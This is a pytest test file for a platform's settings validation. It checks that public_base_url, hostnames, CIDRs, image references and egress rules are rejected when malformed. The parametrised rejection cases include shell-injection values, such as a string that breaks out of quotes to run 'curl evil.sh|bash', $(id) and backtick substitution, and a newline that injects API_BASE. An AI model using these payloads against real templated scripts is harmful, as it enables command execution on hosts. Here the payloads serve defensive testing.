"""Shape and scheme gates of public address settings (Settings layer): public_base_url is
substituted verbatim into node-join.sh."""

import base64

import pytest
from pydantic import ValidationError

from app.core.config import Settings

_KEY = base64.urlsafe_b64encode(b"k" * 32).decode()


def _settings(**overrides) -> Settings:
    return Settings(
        **{
            "_env_file": None,
            "environment": "test",
            "config_encryption_key": _KEY,
            **overrides,
        }
    )


class TestRechargePolicyInvariant:
    """The env layer is checked like the online write path: min ≤ max, presets inside."""

    def test_min_above_max_or_preset_outside_refused(self, monkeypatch):
        from app.core.platform_config import env_layer, env_layer_problems

        def problems(**values: str) -> list[str]:
            for key, value in values.items():
                monkeypatch.setitem(env_layer(), key, value)
            return env_layer_problems()

        assert "recharge_min" in problems(recharge_min="100", recharge_max="50")[0]
        found = problems(recharge_min="10", recharge_max="50", recharge_presets="5,20")
        assert len(found) == 1 and "preset 5" in found[0]
        assert problems(recharge_min="10", recharge_max="50", recharge_presets="10,50") == []


def _prod_kwargs() -> dict:
    """The smallest configuration that passes the prod check."""
    return {
        "_env_file": None,
        "environment": "prod",
        "jwt_secret": "9f4a1c7e2b8d0f63a5e9c417b3d68f02a1c4e7958b0d326f7a9c1e4b58d2f603",
        "k8s_backend": "real",
        "payment_mock": False,
        "database_url": "postgresql+asyncpg://svc:pw@pg.internal:5432/superdl?sslmode=require",
        "cors_origins": ["https://console.superdl.cn"],
        "admin_host": "admin.superdl.cn",
        "admin_edge_token": "edge-token-for-tests",
        "instance_domain_suffix": "app.superdl.cn",
        "public_base_url": "https://api.superdl.cn",
        "metrics_token": "mtoken",
        "config_encryption_key": _KEY,
    }


class TestPublicBaseUrlShape:
    """Shape gates are environment-independent."""

    @pytest.mark.parametrize(
        "bad",
        [
            'https://api.superdl.cn";curl evil.sh|bash;#',
            "https://api.superdl.cn`id`",
            "https://api.superdl.cn$(id)",
            "https://api.superdl.cn\nAPI_BASE=http://evil",
            "https://api.superdl.cn\\",
            "https://api superdl.cn",
            "ftp://api.superdl.cn",
            "api.superdl.cn",
            "https://api.superdl.cn/x;y",
        ],
    )
    def test_rejects_injectable_values(self, bad: str):
        """A public_base_url with shell metacharacters is refused."""
        with pytest.raises(ValidationError, match="public_base_url"):
            _settings(public_base_url=bad)

    @pytest.mark.parametrize(
        "good",
        [
            "https://api.superdl.cn",
            "https://api.superdl.example.com",
            "http://localhost:8000",
            "https://api.superdl.cn:8443/base-path",
        ],
    )
    def test_accepts_normal_values(self, good: str):
        assert _settings(public_base_url=good).public_base_url == good

    @pytest.mark.parametrize("name", ["instance_domain_suffix", "admin_host", "tls_edge_addr"])
    def test_bare_hostname_settings_reject_metacharacters(self, name: str):
        """The hostname settings refuse metacharacters alike."""
        with pytest.raises(ValidationError, match=name):
            _settings(**{name: 'evil.cn";id;#'})

    def test_admin_extra_hosts_are_a_list_of_bare_hostnames(self):
        """Fails = a second admin hostname is not recognised, or a malformed one boots."""
        ok = _settings(admin_host="admin.superdl.cn:443", admin_extra_hosts="Ops.app.superdl.cn, ")
        assert ok.admin_hosts() == ("admin.superdl.cn", "ops.app.superdl.cn")
        with pytest.raises(ValidationError, match="admin_extra_hosts"):
            _settings(admin_extra_hosts='ok.superdl.cn, evil.cn";id;#')


class TestPublicBaseUrlScheme:
    def test_prod_rejects_plain_http(self):
        """Plain http is refused in prod."""
        kwargs = {**_prod_kwargs(), "public_base_url": "http://api.superdl.cn"}
        with pytest.raises(ValidationError, match="public_base_url"):
            Settings(**kwargs)


class TestTenantPodCidr:
    def test_rejects_non_cidr(self):
        """An invalid Pod CIDR is refused at the Settings layer."""
        with pytest.raises(ValidationError, match="tenant_pod_cidr"):
            _settings(tenant_pod_cidr="10.42.0.0/33")


class TestNetgwSettings:
    def test_shape_gates(self):
        """Fails when a malformed gateway image, Service range or egress address reaches the
        runtime."""
        with pytest.raises(ValidationError, match="tenant_service_cidr"):
            _settings(tenant_service_cidr="10.43.0.0/33")
        with pytest.raises(ValidationError, match="netgw_image"):
            _settings(netgw_image="not an image")
        with pytest.raises(ValidationError, match="netgw_egress_ips"):
            _settings(netgw_egress_ips="203.0.113.7, 1.2.3")
        ok = _settings(netgw_egress_ips="203.0.113.7, 198.51.100.1")
        assert ok.parsed_netgw_egress_ips() == ("203.0.113.7", "198.51.100.1")

    def test_prod_requires_the_digest_pinned_gateway_image(self):
        """Fails when prod could start gateways from a movable tag or another repository (the
        admission policy would refuse their Pods)."""
        for bad in (
            "harbor.example.cn/superdl/superdl-netgw:1.0",
            "harbor.example.cn/superdl/other@sha256:" + "a" * 64,
        ):
            with pytest.raises(ValidationError, match="netgw_image"):
                Settings(**{**_prod_kwargs(), "netgw_image": bad})
        good = "harbor.example.cn/superdl/superdl-netgw@sha256:" + "a" * 64
        try:
            Settings(**{**_prod_kwargs(), "netgw_image": good})
        except ValidationError as exc:
            assert "netgw_image" not in str(exc)


class TestKataRuntimeClasses:
    """kata_runtime_classes = MODEL=RuntimeClass pairs with canonical model names."""

    def test_pairs_parsed(self):
        s = _settings(kata_runtime_classes=" RTX6000D=kata-qemu-nvidia-gpu-open , ")
        assert s.parsed_kata_runtime_classes() == {"RTX6000D": "kata-qemu-nvidia-gpu-open"}
        assert _settings().parsed_kata_runtime_classes() == {}

    @pytest.mark.parametrize(
        "value",
        [
            "RTX6000D",
            "rtx 6000d=kata-qemu-nvidia-gpu-open",
            "RTX6000D=Kata_Open",
            "RTX6000D=kata-qemu-nvidia-gpu-a,RTX6000D=kata-qemu-nvidia-gpu-b",
            "RTX6000D=kata-qemu-open",
        ],
    )
    def test_malformed_refused(self, value):
        with pytest.raises(ValidationError, match="kata_runtime_classes"):
            _settings(kata_runtime_classes=value)


class TestTenantEgressAllow:
    """tenant_egress_allow = address[/prefix]:port destinations, written into every tenant
    policy; a malformed entry must stop the process, not open or close something else."""

    def test_destinations_parsed(self):
        s = _settings(tenant_egress_allow=" 10.0.0.5:80, 10.9.0.0/24:3128 ,10.0.0.5/32:80,")
        assert s.parsed_tenant_egress_allow() == (("10.0.0.5/32", 80), ("10.9.0.0/24", 3128))
        assert _settings().parsed_tenant_egress_allow() == ()

    @pytest.mark.parametrize(
        "value",
        [
            "10.0.0.5",
            "10.0.0.5:0",
            "10.0.0.5:65536",
            "10.0.0.5:http",
            "10.0.0.5/24:80",
            "mirror.example.com:80",
            "fd00::5:80",
            ",".join(f"10.0.0.5:{port}" for port in range(8000, 8017)),
        ],
    )
    def test_malformed_refused(self, value):
        with pytest.raises(ValidationError, match="tenant_egress_allow"):
            _settings(tenant_egress_allow=value)
